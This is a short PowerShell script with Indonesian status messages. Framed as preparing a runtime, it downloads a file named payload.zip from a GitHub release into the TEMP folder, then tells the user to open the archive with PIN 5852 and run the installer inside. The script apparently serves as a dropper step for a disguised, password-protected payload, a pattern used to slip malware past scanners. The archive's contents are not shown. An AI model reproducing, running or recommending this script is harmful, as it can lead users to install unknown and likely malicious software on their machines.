$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-fh.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/RL8/peroxy-fh/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
